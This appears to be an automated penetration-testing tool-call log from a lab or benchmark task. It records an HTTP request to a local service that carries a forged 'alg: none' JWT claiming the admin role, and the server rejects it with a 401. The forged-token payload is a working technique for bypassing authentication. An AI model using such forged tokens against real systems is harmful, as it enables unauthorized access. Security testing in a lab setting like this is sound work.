# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3
- **Identifier**: forge_admin_jwt_no_trailing_do
- **Call ID**: 3Kuf4Dt8v5g5rqkpgCFuzr2ryVJ

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: token=eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VybmFtZSI6InVzZXIiLCJyb2xlIjoiYWRtaW4ifQ'
https: auto
method: GET
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:5003/profile
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:5003/profile)
[info] request packet (274 bytes):
GET /profile HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: token=eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VybmFtZSI6InVzZXIiLCJyb2xlIjoiYWRtaW4ifQ


[info] remote 127.0.0.1:5003 is open
[info] dns: 354ns, connect: 231.727µs, server: 3.495803ms, total: 14.825122ms
[info] response: HTTP/1.1 401 UNAUTHORIZED (body size: 28)
[info] request packet [size:274] saved to /home/djx/yakit-projects/temp/http-request-2305829487.txt
[info] response packet [size:203] saved to /home/djx/yakit-projects/temp/http-response-3269050656.txt
[info] response packet (203 bytes):
HTTP/1.1 401 UNAUTHORIZED
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Mon, 14 Dec 2026 12:16:20 GMT
Content-Type: application/json
Connection: close
Content-Length: 28

{"message":"Invalid token"}

``````````

## STDERR

(empty)
